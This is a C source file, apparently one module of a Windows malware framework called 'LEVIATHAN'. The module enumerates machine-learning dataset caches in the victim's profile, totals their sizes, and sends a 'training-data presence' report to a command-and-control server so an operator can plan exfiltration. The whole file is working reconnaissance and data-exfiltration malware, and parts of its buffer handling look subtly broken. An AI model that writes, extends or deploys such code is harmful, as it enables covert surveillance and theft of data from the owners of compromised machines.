/*
 * LEVIATHAN — TRAINING DATA RAIDER (Tier 10, AI/ML Warfare)
 * Locates and fingerprints training-data caches on the host. Many ML
 * tools cache tokenized datasets to .cache/, .torch/, .datasets/,
 * %LOCALAPPDATA%\transformers-cache, etc. This role enumerates those
 * directories, sums their byte sizes, and ships a small "training-data
 * presence" report to C2 so the operator can decide whether to
 * schedule a real exfiltration job.
 */

#include "../include/roles.h"
#include <shlobj.h>

static const char *g_ml_cache_paths[] = {
    "\\.cache\\torch",
    "\\.cache\\huggingface",
    "\\.datasets\\",
    "\\AppData\\Local\\transformers-cache",
    "\\AppData\\Local\\Triton\\deps",
    "\\AppData\\Local\\PyTorch\\",
    "\\AppData\\Local\\TensorFlow\\",
    "\\AppData\\Local\\JAX\\",
    NULL
};

void lv_role_training_data_raider(void) {
    char home[MAX_PATH] = { 0 };
    if (!SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, home))) return;

    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x54445254;       /* "TDRT" */
    p += 4;

    u32 found = 0;
    u64 total_bytes = 0;
    for (u32 i = 0; g_ml_cache_paths[i] && p + 16 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", home, g_ml_cache_paths[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        WIN32_FIND_DATAA fd;
        char glob[MAX_PATH];
        int g = snprintf(glob, sizeof(glob), "%s*", full);
        if (g <= 0 || g >= (int)sizeof(glob)) continue;

        HANDLE fh = FindFirstFileA(glob, &fd);
        if (fh == INVALID_HANDLE_VALUE) continue;

        found++;
        u32 sub_total = 0;
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            sub_total += fd.nFileSizeLow;
        } while (FindNextFileA(fh, &fd));
        FindClose(fh);

        if (p + 12 < sizeof(digest)) {
            digest[p++] = (u8)i;
            *(u64 *)(digest + p) = sub_total;
            p += 8;
        }
        total_bytes += sub_total;
    }

    *(u32 *)(digest + 4) = found;
    if (p + 8 < sizeof(digest)) {
        *(u64 *)(digest + p) = total_bytes;
        p += 8;
    }

    if (p > 8) lv_c2_send(digest, p);
}
